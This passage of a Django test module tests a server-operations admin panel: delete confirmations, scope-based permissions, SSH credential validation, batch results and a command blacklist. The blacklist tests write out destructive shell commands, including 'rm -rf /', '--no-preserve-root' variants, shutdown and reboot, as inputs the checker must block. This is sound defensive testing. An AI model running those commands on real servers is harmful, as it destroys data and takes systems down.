        self.assertIn('function autoSizeNativeSelects(root)', common_js)
        self.assertIn('var width = Math.ceil(textWidth + padding + border + arrow)', common_js)

    def test_credential_list_columns_are_mapped_and_complete(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn("field: 'server_count', title: '关联服务器'", source)
        self.assertIn("field: 'scope_node', title: '数据范围节点'", source)
        self.assertIn("field: 'create_time', title: t('common.createTime')", source)
        self.assertIn("field: 'update_time', title: t('common.updateTime')", source)
        self.assertIn(
            "return '<span class=\"auth-tag password\">' + t('server.auth.password') + '</span>';",
            source,
        )
        self.assertIn(
            "'<span class=\"layui-badge layui-bg-green\">' + t('common.enable') + '</span>'",
            source,
        )
        self.assertIn('data-i18n="server.auth.password">密码认证', source)
        self.assertIn('d.update_time || d.create_time', source)
        self.assertIn('LayuiUI.detailDialog({', source)
        self.assertIn("btn: [t('common.cancel')]", source)


class DeleteSafetyTests(TestCase):
    """删除接口的失败路径与二次确认覆盖。"""

    def setUp(self):
        self.admin = get_user_model().objects.create_superuser(
            username='delete-safety-admin', email='delete-safety@example.com',
            password='pass12345'
        )
        force_login_with_token(self.client, self.admin)

    def test_missing_delete_targets_return_404_not_500(self):
        for url in (
            '/admin/api/ops/credentials/999999/delete/',
            '/admin/api/ops/monitor/999999/delete/',
            '/admin/api/rbac/constraints/mutex/999999/',
            '/admin/api/rbac/constraints/prerequisite/999999/',
        ):
            with self.subTest(url=url):
                response = self.client.delete(url)
                self.assertEqual(response.status_code, 404)

    def test_delete_helpers_do_not_shadow_translation_function(self):
        root = Path(__file__).resolve().parents[2]
        for path in (root / 'django_layuix').rglob('*.py'):
            if 'migrations' in path.parts or path.name == 'tests.py':
                continue
            with self.subTest(path=str(path.relative_to(root))):
                self.assertNotIn('deleted, _ = ', path.read_text(encoding='utf-8-sig'))


class DeleteSafetyUiTests(SimpleTestCase):
    """所有 UI 删除请求必须经过统一二次确认。"""

    def test_unified_confirm_delete_is_exported_and_used(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8-sig')
        self.assertIn('confirmDelete: confirmDelete', common)

        constraints = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                       / 'constraints.html').read_text(encoding='utf-8-sig')
        self.assertIn("LayuiUI.confirmDelete(t('common.deleteConfirmObject', [name])", constraints)
        self.assertIn(
            "LayuiUI.confirmDelete(t('common.deleteConfirmObject', [name]), function() {\n"
            "            deleteApi('/admin/api/rbac/constraints/prerequisite/'",
            constraints,
        )

        server = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn("t('ops.credential.deleteImpact',[d.server_count])", server)
        self.assertIn("LayuiUI.confirmDelete(t('common.deleteConfirmObject',[d.name])", server)


class OpsReviewSafetyTests(TestCase):
    """全面审查确认的后端安全与数据契约修复。"""

    def setUp(self):
        from django_layuix.ops.models import Server

        self.west_server = Server.objects.create(
            name='西区服务器', host='10.0.9.1', username='root',
            scope_node='west-region',
        )
        self.user = get_user_model().objects.create_user(
            username='ops-review-scoped', password='pass12345'
        )
        role = Role.objects.create(
            name='东区审查角色', code='ops-review-east', scope_node='east-region'
        )
        for permission in ('server:add', 'server:edit'):
            role.menus.add(Menu.objects.create(
                name=permission, menu_type=3, permission=permission
            ))
        self.user.roles.add(role)
        force_login_with_token(self.client, self.user)

    def test_scheduled_save_rejects_out_of_scope_task(self):
        from django_layuix.ops.models import ScheduledCommand

        task = ScheduledCommand.objects.create(
            name='西区任务', code='ops-review-task', cron_expression='* * * * *',
            command='uptime', timeout=30, is_active=True,
        )
        task.servers.set([self.west_server])
        response = self.client.post('/admin/api/ops/scheduled-commands/save/', {
            'id': task.pk, 'version': task.version, 'name': '越权修改',
            'code': task.code, 'cron_expression': '* * * * *',
            'command': 'id', 'timeout': 30, 'server_ids': [],
        }, content_type='application/json')
        self.assertEqual(response.status_code, 404)
        task.refresh_from_db()
        self.assertEqual(task.name, '西区任务')

    def test_server_create_rejects_credential_type_mismatch(self):
        from django_layuix.ops.models import Credential

        credential = Credential.objects.create(
            name='东区密码凭据', code='ops-review-password', cred_type='password',
            password='secret', scope_node='east-region',
        )
        response = self.client.post('/admin/api/ops/servers/create/', {
            'name': '东区服务器', 'host': '10.0.9.2', 'username': 'root',
            'auth_type': 'key', 'scope_node': 'east-region',
            'credential_id': credential.pk,
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)

    def test_audit_scope_snapshot_filters_without_server(self):
        from django_layuix.ops.common_views import _visible_ssh_operation_logs
        from django_layuix.ops.models import SshOperationLog

        east_log = SshOperationLog.objects.create(
            command='uptime', scope_node='east-region'
        )
        west_log = SshOperationLog.objects.create(
            command='id', scope_node='west-region'
        )
        visible = _visible_ssh_operation_logs(
            SshOperationLog.objects.all(), self.user
        )
        self.assertIn(east_log, visible)
        self.assertNotIn(west_log, visible)


class OpsConsistencyReviewTests(SimpleTestCase):
    """全面审查确认的前端一致性修复。"""

    def test_tag_multi_select_has_single_shared_implementation(self):
        root = Path(__file__).resolve().parents[2]
        base = root / 'django_layuix' / 'static' / 'layui'
        common = (base / 'js' / 'common.js').read_text(encoding='utf-8-sig')
        server = (base / 'pages' / 'server.html').read_text(encoding='utf-8-sig')
        user = (base / 'pages' / 'user.html').read_text(encoding='utf-8-sig')
        self.assertIn('function renderTagMultiSelect(', common)
        self.assertIn('tagMultiSelect: renderTagMultiSelect', common)
        self.assertIn('LayuiUI.tagMultiSelect(', server)
        self.assertIn('LayuiUI.tagMultiSelect(', user)
        self.assertNotIn('function initRoleMultiSelect(', user)

    def test_delete_confirmation_and_filter_selects_are_unified(self):
        root = Path(__file__).resolve().parents[2]
        base = root / 'django_layuix' / 'static' / 'layui'
        common = (base / 'js' / 'common.js').read_text(encoding='utf-8-sig')
        data_admin = (base / 'js' / 'data-admin.js').read_text(encoding='utf-8-sig')
        self.assertIn("t('common.deleteConfirmTitle')", common)
        self.assertIn('window.LayuiUI.confirmDelete(message, callback)', data_admin)
        self.assertIn(
            ".search-fields select[lay-ignore], .data-toolbar select[lay-ignore]",
            common,
        )
        self.assertIn('data-control-exempt', common)
        log = (base / 'pages' / 'log.html').read_text(encoding='utf-8-sig')
        self.assertIn('id="moduleSelect" class="data-status" lay-search data-auto-width', log)
        self.assertIn('lay-filter="status" class="data-status" lay-ignore', log)
        css = (base / 'css' / 'data-admin.css').read_text(encoding='utf-8-sig')
        for dead in ('.data-code {', '.data-tag-success {', '.data-empty {'):
            self.assertNotIn(dead, css)

    def test_tag_multi_select_resolves_jquery_without_global_dollar(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8-sig')
        self.assertIn(
            'var $ = (api && api.$) || window.jQuery || window.$;',
            common,
        )

    def test_tag_multi_select_placeholder_aligns_left(self):
        root = Path(__file__).resolve().parents[2]
        css = (root / 'django_layuix' / 'static' / 'layui' / 'css'
               / 'admin.css').read_text(encoding='utf-8-sig')
        self.assertIn('.ops-multi-select__tags { display: flex; flex: 0 1 auto;', css)
        self.assertIn('flex: 1 1 auto; text-align: left;', css)
        self.assertIn('.ops-multi-select__control > .layui-edge { flex: 0 0 auto; margin-left: auto; }', css)

    def test_log_module_select_uses_layui_scrollable_dropdown(self):
        root = Path(__file__).resolve().parents[2]
        base = root / 'django_layuix' / 'static' / 'layui'
        log = (base / 'pages' / 'log.html').read_text(encoding='utf-8-sig')
        common = (base / 'js' / 'common.js').read_text(encoding='utf-8-sig')
        css = (base / 'css' / 'data-admin.css').read_text(encoding='utf-8-sig')
        self.assertIn('id="moduleSelect" class="data-status" lay-search data-auto-width', log)
        self.assertNotIn('id="moduleSelect" class="data-status" lay-ignore', log)
        self.assertIn('.search-fields select[data-auto-width]', common)
        self.assertIn("wrapper.classList.contains('layui-form-select')", common)
        self.assertIn('.search-fields .layui-form-select dl { max-height: 260px; }', css)

    def test_page_permission_map_keeps_builtin_pages(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8-sig')
        self.assertIn("'/static/layui/pages/server-terminal.html': 'server:terminal_shell'", common)
        self.assertIn(
            'Object.assign({}, PAGE_PERMISSION_MAP, root.currentUser.page_permissions)',
            common,
        )

    def test_ops_detail_dialogs_share_one_component(self):
        root = Path(__file__).resolve().parents[2]
        base = root / 'django_layuix' / 'static' / 'layui'
        common = (base / 'js' / 'common.js').read_text(encoding='utf-8-sig')
        css = (base / 'css' / 'admin.css').read_text(encoding='utf-8-sig')
        server = (base / 'pages' / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn('function openDetailDialog(config)', common)
        self.assertIn('detailDialog: openDetailDialog', common)
        self.assertIn('.ops-detail-row', css)
        self.assertNotIn('.ops-credential-detail', server)
        self.assertIn('LayuiUI.detailDialog({', server)
        self.assertIn("field:'create_time',title:t('common.createTime')", server)

    def test_batch_result_table_has_time_columns(self):
        root = Path(__file__).resolve().parents[2]
        server = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn("field: 'create_time', title: I18N.trSource('创建时间')", server)
        self.assertIn("field: 'execute_time', title: I18N.trSource('执行时间')", server)
        command_views = (root / 'django_layuix' / 'ops'
                         / 'command_views.py').read_text(encoding='utf-8-sig')
        self.assertIn("'create_time': fmt_time(batch_created_at or execute_at)", command_views)
        self.assertIn("'execute_time': fmt_time(execute_at)", command_views)

    def test_batch_form_has_spacing_from_result_table(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn(
            '.ops-batch-form { display: flex; flex-wrap: wrap; align-items: center; gap: 8px 12px; margin-bottom: 12px; }',
            source,
        )

    def test_capability_filters_have_no_fixed_gaps(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8-sig')
        self.assertIn('.cap-filter { position: relative; display: flex; align-items: center; flex: 0 0 auto; min-width: 0; }', source)
        self.assertIn('.cap-filter__actions { display: flex; gap: 8px; margin-left: auto; }', source)
        self.assertIn('id="filter-mcp"', source)

    def test_batch_result_panel_has_no_duplicate_empty_hint(self):
        root = Path(__file__).resolve().parents[2]
        server = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        self.assertNotIn('id="batchSummary"', server)
        self.assertNotIn('<h3 class="ops-panel-title"><i class="layui-icon layui-icon-console"></i>执行结果</h3>', server)
        self.assertIn('renderBatchResults([]);', server)
        self.assertIn('renderBatchResults(items);', server)


class CommandBlacklistTests(TestCase):
    """动态命令黑名单：策略、缓存与管理 API。"""

    def setUp(self):
        from django.contrib.auth import get_user_model
        from django.core.cache import cache

        cache.clear()
        self.user = get_user_model().objects.create_superuser(
            username='blacklist-admin', email='', password='pass12345'
        )
        force_login_with_token(self.client, self.user)

    def tearDown(self):
        from django.core.cache import cache
        cache.clear()

    def test_seeded_blacklist_allows_common_commands(self):
        from django_layuix.ops.views import check_command_safety

        self.assertIsNone(check_command_safety('du -h'))
        self.assertIsNone(check_command_safety('sort /tmp/data.txt'))
        self.assertIsNotNone(check_command_safety('rm -rf /'))

    def test_rule_change_invalidates_cache(self):
        from django_layuix.ops.command_policy import get_blacklist_patterns
        from django_layuix.ops.models import CommandBlacklist
        from django_layuix.ops.views import check_command_safety

        rules = get_blacklist_patterns()
        self.assertNotIn('review-blocker', [rule['pattern'] for rule in rules])
        CommandBlacklist.objects.create(
            name='review-blocker', pattern=r'review-blocker',
            description='测试规则',
        )
        self.assertIn('review-blocker', [rule['pattern'] for rule in get_blacklist_patterns()])
        self.assertIsNotNone(check_command_safety('review-blocker --now'))

    def test_blacklist_api_crud(self):
        from django_layuix.ops.models import CommandBlacklist

        response = self.client.post('/admin/api/ops/command-blacklist/save/', {
            'name': 'api-test-block', 'pattern': r'api-test-block',
            'description': '接口测试', 'is_active': True,
        }, content_type='application/json')
        self.assertEqual(response.status_code, 200)
        row = CommandBlacklist.objects.get(name='api-test-block')
        listed = self.client.get(
            '/admin/api/ops/command-blacklist/?keyword=api-test-block'
        ).json()
        self.assertEqual(listed['code'], 200)
        self.assertEqual(listed['data']['list'][0]['id'], row.pk)
        deleted = self.client.post(
            '/admin/api/ops/command-blacklist/%s/delete/' % row.pk
        )
        self.assertEqual(deleted.status_code, 200)
        self.assertFalse(CommandBlacklist.objects.filter(pk=row.pk).exists())

    def test_contains_match_type_blocks_plain_text(self):
        from django_layuix.ops.models import CommandBlacklist
        from django_layuix.ops.views import check_command_safety

        CommandBlacklist.objects.create(
            name='文本规则', match_type='contains', pattern='danger-script',
        )
        self.assertIsNotNone(check_command_safety('bash /tmp/danger-script.sh'))
        self.assertIsNone(check_command_safety('bash /tmp/safe-script.sh'))

    def test_blacklist_list_is_ordered_by_create_time_desc(self):
        from datetime import timedelta

        from django.utils import timezone

        from django_layuix.ops.models import CommandBlacklist

        older = CommandBlacklist.objects.create(name='排序旧规则', pattern='old-rule')
        newer = CommandBlacklist.objects.create(name='排序新规则', pattern='new-rule')
        CommandBlacklist.objects.filter(pk=older.pk).update(
            create_time=timezone.now() - timedelta(days=1)
        )
        rows = self.client.get(
            '/admin/api/ops/command-blacklist/?page_size=100'
        ).json()['data']['list']
        ids = [row['id'] for row in rows]
        self.assertLess(ids.index(newer.pk), ids.index(older.pk))

    def test_blacklist_api_rejects_get_delete_and_parses_bool(self):
        from django_layuix.ops.models import CommandBlacklist

        created = self.client.post('/admin/api/ops/command-blacklist/save/', {
            'name': 'api-bool-test', 'pattern': r'api-bool-test',
            'description': '', 'is_active': 'false',
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200)
        row = CommandBlacklist.objects.get(name='api-bool-test')
        self.assertFalse(row.is_active)
        response = self.client.get(
            '/admin/api/ops/command-blacklist/%s/delete/' % row.pk
        )
        self.assertEqual(response.status_code, 405)
        self.assertTrue(CommandBlacklist.objects.filter(pk=row.pk).exists())
        row.delete()

    def test_cache_backend_failure_does_not_break_command_check(self):
        from django_layuix.ops.command_policy import clear_blacklist_cache, get_blacklist_patterns
        from django_layuix.ops.views import check_command_safety

        with mock.patch('django_layuix.ops.command_policy.cache.get', side_effect=Exception), \
                mock.patch('django_layuix.ops.command_policy.cache.set', side_effect=Exception), \
                mock.patch('django_layuix.ops.command_policy.cache.delete', side_effect=Exception):
            clear_blacklist_cache()
            self.assertTrue(get_blacklist_patterns())
            self.assertIsNone(check_command_safety('du -h'))
            self.assertIsNotNone(check_command_safety('rm -rf /'))

    def test_terminal_ui_uses_xterm_style_and_policy_hint(self):
        root = Path(__file__).resolve().parents[2]
        terminal = (root / 'django_layuix/static/layui/pages/server-terminal.html'
                    ).read_text(encoding='utf-8-sig')
        self.assertIn('在终端内直接输入命令，回车执行', terminal)
        self.assertIn("function initialThemeMode() {\n        return 'dark';\n    }", terminal)
        consumer = (root / 'django_layuix/ops/consumers.py'
                    ).read_text(encoding='utf-8-sig')
        self.assertIn('Terminal command policy check failed', consumer)

    def test_ops_page_exposes_blacklist_tab(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn('data-tab="blacklist"', source)
        self.assertIn('id="blacklistTable"', source)
        self.assertIn("field: 'create_time', title: t('common.createTime')", source)
        self.assertIn("field: 'match_type'", source)
        self.assertIn("event: 'view', label: t('common.view')", source)
        self.assertIn('openBlacklistDetail(obj.data)', source)
        self.assertIn('name="match_type"', source)
        self.assertIn("'/admin/api/ops/command-blacklist/'", source)


class SshKeyAuthReviewTests(TestCase):
    """SSH 密钥认证链路审查回归。"""

    def setUp(self):
        from django.contrib.auth import get_user_model

        self.user = get_user_model().objects.create_superuser(
            username='key-auth-admin', email='', password='pass12345'
        )
        force_login_with_token(self.client, self.user)

    def test_credential_save_rejects_key_type_without_private_key(self):
        response = self.client.post('/admin/api/ops/credentials/save/', {
            'name': '空私钥凭据', 'code': 'key-auth-empty',
            'cred_type': 'key', 'private_key': '',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)

    def test_server_create_rejects_key_auth_without_key_material(self):
        from django_layuix.ops.models import Credential

        credential = Credential.objects.create(
            name='空私钥凭据', code='key-auth-server-empty',
            cred_type='key', private_key='',
        )
        response = self.client.post('/admin/api/ops/servers/create/', {
            'name': '密钥认证服务器', 'host': '127.0.0.100', 'username': 'root',
            'auth_type': 'key', 'credential_id': credential.pk,
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)

    def test_server_update_rejects_switch_to_key_without_private_key(self):
        from django_layuix.ops.models import Server

        server = Server.objects.create(
            name='密码认证服务器', host='127.0.0.101', username='root',
            auth_type='password', password='secret',
        )
        response = self.client.put(
            '/admin/api/ops/servers/%s/update/' % server.pk,
            {'auth_type': 'key', 'version': server.version},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        server.refresh_from_db()
        self.assertEqual(server.auth_type, 'password')

    def test_get_ssh_client_fails_loudly_when_key_is_missing(self):
        from django_layuix.ops.models import Server

        server = Server.objects.create(
            name='缺私钥服务器', host='127.0.0.102', username='root',
            auth_type='key',
        )
        with self.assertRaisesRegex(ValueError, '缺少有效的私钥'):
            server.get_ssh_client()


class FinalReviewRegressionTests(TestCase):
    """全面审查发现的隐藏问题回归。"""

    def test_blacklist_blocks_regex_variants_and_bracketed_paste(self):
        from django_layuix.ops.views import check_command_safety

        for command in (
            'rm -rf /*', 'rm -fr /*', 'rm -rf --no-preserve-root /',
            'shutdown;', 'reboot;',
            '\x1b[200~rm -rf /\x1b[201~\r',
        ):
            with self.subTest(command=command):
                self.assertIsNotNone(check_command_safety(command))

    def test_server_scope_change_revalidates_existing_credential(self):
        from cryptography.fernet import Fernet

        from django_layuix.ops.models import Credential, Server

        with override_settings(LAYUIX_OPS_FERNET_KEY=Fernet.generate_key().decode()):
            credential = Credential.objects.create(
                name='密钥凭据', code='review-scope-key', cred_type='key',
                private_key='private-key', scope_node='east-region',
            )
            server = Server.objects.create(
                name='范围服务器', host='127.0.0.120', username='root',
                auth_type='key', credential=credential, scope_node='east-region',
            )
            admin = get_user_model().objects.create_superuser(
                username='review-scope-admin', email='', password='pass12345'
            )
            force_login_with_token(self.client, admin)
            response = self.client.put(
                '/admin/api/ops/servers/%s/update/' % server.pk,
                {'scope_node': 'west-region', 'version': server.version},
                content_type='application/json',
            )
            self.assertEqual(response.status_code, 400)
            server.refresh_from_db()
            self.assertEqual(server.scope_node, 'east-region')

    def test_scheduled_update_rejects_cross_scope_task(self):
        from django.contrib.auth import get_user_model

        from django_layuix.ops.models import ScheduledCommand, Server
        from django_layuix.rbac.models import Menu, Role

        east = Server.objects.create(
            name='东区任务服务器', host='127.0.0.121', username='root',
            scope_node='east-region',
        )
        west = Server.objects.create(
            name='西区任务服务器', host='127.0.0.122', username='root',
            scope_node='west-region',
        )
        task = ScheduledCommand.objects.create(
            name='跨范围任务', code='review-cross-scope-task',
            cron_expression='* * * * *', command='uptime',
        )
        task.servers.set([east, west])
        user = get_user_model().objects.create_user(
            username='review-task-user', password='pass12345'
        )
        role = Role.objects.create(
            name='东区任务角色', code='review-task-east', scope_node='east-region'
        )
        role.menus.add(Menu.objects.create(
            name='编辑服务器', menu_type=3, permission='server:edit'
        ))
        user.roles.add(role)
        force_login_with_token(self.client, user)
        response = self.client.post('/admin/api/ops/scheduled-commands/save/', {
            'id': task.pk, 'version': task.version, 'name': task.name,
            'code': task.code, 'cron_expression': task.cron_expression,
            'command': 'id', 'server_ids': [east.pk],
        }, content_type='application/json')
        self.assertEqual(response.status_code, 403)
        task.refresh_from_db()
        self.assertEqual(task.command, 'uptime')
        self.assertEqual(set(task.servers.values_list('pk', flat=True)), {east.pk, west.pk})

    def test_audit_list_exposes_data_source(self):
        from django.contrib.auth import get_user_model

        from django_layuix.ops.models import SshOperationLog

        SshOperationLog.objects.create(
            source='scheduled', command='uptime', success=True,
        )
        admin = get_user_model().objects.create_superuser(
            username='audit-source-admin', email='', password='pass12345'
        )
        force_login_with_token(self.client, admin)
        response = self.client.get('/admin/api/ops/ssh-logs/')
        self.assertEqual(response.status_code, 200)
        row = response.json()['data']['list'][0]
        self.assertEqual(row['source'], 'scheduled')
        self.assertEqual(row['source_display'], '定时任务')
        detail = self.client.get(
            '/admin/api/ops/ssh-logs/%s/' % row['id']
        ).json()
        self.assertEqual(detail['data']['source'], 'scheduled')

    def test_audit_source_ui_is_present(self):
        root = Path(__file__).resolve().parents[2]
        server = (root / 'django_layuix/static/layui/pages/server.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn("field:'source_display'", server)
        self.assertIn("I18N.trSource('数据来源')", server)
        self.assertIn('数据来源：</strong>', server)

    def test_terminal_block_keeps_connection_state(self):
        root = Path(__file__).resolve().parents[2]
        base = root / 'django_layuix'
        consumer = (base / 'ops' / 'consumers.py').read_text(encoding='utf-8-sig')
        terminal = (base / 'static' / 'layui' / 'pages'
                    / 'server-terminal.html').read_text(encoding='utf-8-sig')
        self.assertIn("_send_status('blocked', reason)", consumer)
        self.assertIn("_send_status('policy_error',", consumer)
        self.assertIn("status === 'blocked' || status === 'policy_error'", terminal)
        self.assertIn('setStatus(\'已连接\', \'connected\')', terminal)
        self.assertIn('refitTerminal()', terminal)

    def test_reviewed_ui_contracts(self):
        root = Path(__file__).resolve().parents[2]
        base = root / 'django_layuix/static/layui'
        server = (base / 'pages' / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn('data-tab="blacklist" data-permission="server:edit"', server)
        self.assertNotIn('lay-filter="blacklistMatchType"', server)
        self.assertIn('id="credPasswordField"', server)
        self.assertIn('id="credPrivateKeyField"', server)
        self.assertIn("layero.on('change','input[name=\"cred_type\"]',syncCredFields)", server)
        self.assertIn('/detail/', server)
        self.assertIn("I18N.trSource('复用凭据')", server)
        self.assertNotIn("layero.find('[name=\"private_key\"]').val(editData.private_key || '')", server)


class MessageLayoutTests(SimpleTestCase):
    """消息推送页左右分栏比例。"""

    def test_message_layout_uses_one_third_and_two_thirds(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/message.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn(
            'grid-template-columns: minmax(0, 1fr) minmax(0, 2fr)', source
        )
        self.assertNotIn('flex: 0 0 320px', source)
        self.assertIn('grid-template-columns: minmax(0, 1fr);', source)


class BatchResultPersistenceTests(TestCase):
    """批量执行结果持久化，不再依赖缓存。"""

    def setUp(self):
        from django.contrib.auth import get_user_model

        self.user = get_user_model().objects.create_superuser(
            username='batch-persist-admin', email='', password='pass12345'
        )
        force_login_with_token(self.client, self.user)

    def test_batch_result_survives_cache_clear_and_is_returned_by_api(self):
        import json as json_module
        from unittest import mock

        from django.core.cache import cache
        from django_layuix.ops.models import BatchExecutionResult, Server

        server = Server.objects.create(
            name='持久化服务器', host='127.0.0.130', username='root'
        )
        cache.clear()
        with mock.patch(
            'django_layuix.ops.views.execute_on_server',
            return_value=({
                'server_id': server.pk, 'server_name': server.name,
                'success': True, 'exit_code': 0, 'output': 'ok', 'error': '',
                'duration_ms': 12,
            }, None),
        ):
            response = self.client.post('/admin/api/ops/batch-exec/', json_module.dumps({
                'server_ids': [server.pk], 'command': 'echo ok', 'timeout': 30,
            }), content_type='application/json')
        self.assertEqual(response.status_code, 200)
        self.assertEqual(BatchExecutionResult.objects.count(), 1)
        cache.clear()
        listed = self.client.get('/admin/api/ops/batch-exec/results/').json()
        self.assertEqual(listed['code'], 200)
        row = listed['data']['list'][0]
        self.assertEqual(row['server_name'], server.name)
        self.assertEqual(row['command'], 'echo ok')
        self.assertTrue(row['create_time'])
        self.assertTrue(row['execute_time'])

    def test_batch_results_page_loads_from_database(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn("'/admin/api/ops/batch-exec/results/?page=1&page_size=100'", source)
        self.assertIn('function loadBatchResults()', source)
        self.assertIn('loadBatchResults();', source)


class MenuIconPreviewTests(SimpleTestCase):
    """菜单图标预览只显示图标，不溢出固定预览框。"""

    def test_icon_preview_does_not_append_class_text(self):
        root = Path(__file__).resolve().parents[2]
        menu = (root / 'django_layuix/static/layui/pages/menu.html'
                ).read_text(encoding='utf-8-sig')
        css = (root / 'django_layuix/static/layui/css/admin.css'
               ).read_text(encoding='utf-8-sig')
        self.assertNotIn("append(document.createTextNode(val))", menu)
        self.assertNotIn("append(document.createTextNode(icon))", menu)
        self.assertIn(".attr('title', val)", menu)
        self.assertIn(".attr('title', icon)", menu)
        self.assertIn('.ui-icon-preview i { display: block; line-height: 1; }', css)


class OAuth2FormTests(SimpleTestCase):
    """OAuth2 客户端表单样式与字段契约。"""

    def test_public_client_uses_radio_group(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/oauth2-settings.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn('oauth2-field--choice', source)
        self.assertIn('name="is_public" value="1"', source)
        self.assertIn('name="is_public" value="0"', source)
        self.assertNotIn('id="oauth2ClientPublic"', source)
        self.assertNotIn('var publicInput =', source)
        self.assertIn("form.querySelector('input[name=\"is_public\"]:checked')", source)


class ServerDetailCredentialNameTests(TestCase):
    """服务器详情与查看弹窗应展示凭据名称而非编号。"""

    def test_detail_returns_credential_name(self):
        from cryptography.fernet import Fernet

        from django.contrib.auth import get_user_model

        from django_layuix.ops.models import Credential, Server

        with override_settings(LAYUIX_OPS_FERNET_KEY=Fernet.generate_key().decode()):
            credential = Credential.objects.create(
                name='生产部署密钥', code='view-credential-name', cred_type='key',
                private_key='private-key',
            )
            server = Server.objects.create(
                name='查看服务器', host='127.0.0.131', username='root',
                credential=credential,
            )
            admin = get_user_model().objects.create_superuser(
                username='server-view-admin', email='', password='pass12345'
            )
            force_login_with_token(self.client, admin)
            response = self.client.get(
                '/admin/api/ops/servers/%s/detail/' % server.pk
            )
            self.assertEqual(response.status_code, 200)
            self.assertEqual(response.json()['data']['credential_name'], credential.name)

    def test_view_dialog_prefers_credential_name(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn("d.credential_name || (d.credential_id ?", source)


class TerminalAuditEncodingTests(SimpleTestCase):
    """终端审计解码与显示文本清洗。"""

    def test_sanitize_terminal_text_removes_ansi_and_control_chars(self):
        from django_layuix.ops.security import sanitize_terminal_text

        raw = '\x1b(B\x1b[mti\x7fop\r\nls\x00'
        self.assertEqual(sanitize_terminal_text(raw), 'tiop\nls')

    def test_split_utf8_is_decoded_incrementally(self):
        from django_layuix.ops.consumers import SshTerminalConsumer

        consumer = SshTerminalConsumer()
        consumer._ensure_state()
        consumer._append_audit_output('中'.encode('utf-8')[:2])
        consumer._append_audit_output('中'.encode('utf-8')[2:])
        self.assertEqual(consumer._audit_output_text, '中')

    def test_consumer_uses_incremental_decoders(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/ops/consumers.py'
                  ).read_text(encoding='utf-8-sig')
        self.assertIn("codecs.getincrementaldecoder('utf-8')('replace')", source)
        self.assertIn('sanitize_terminal_text', source)
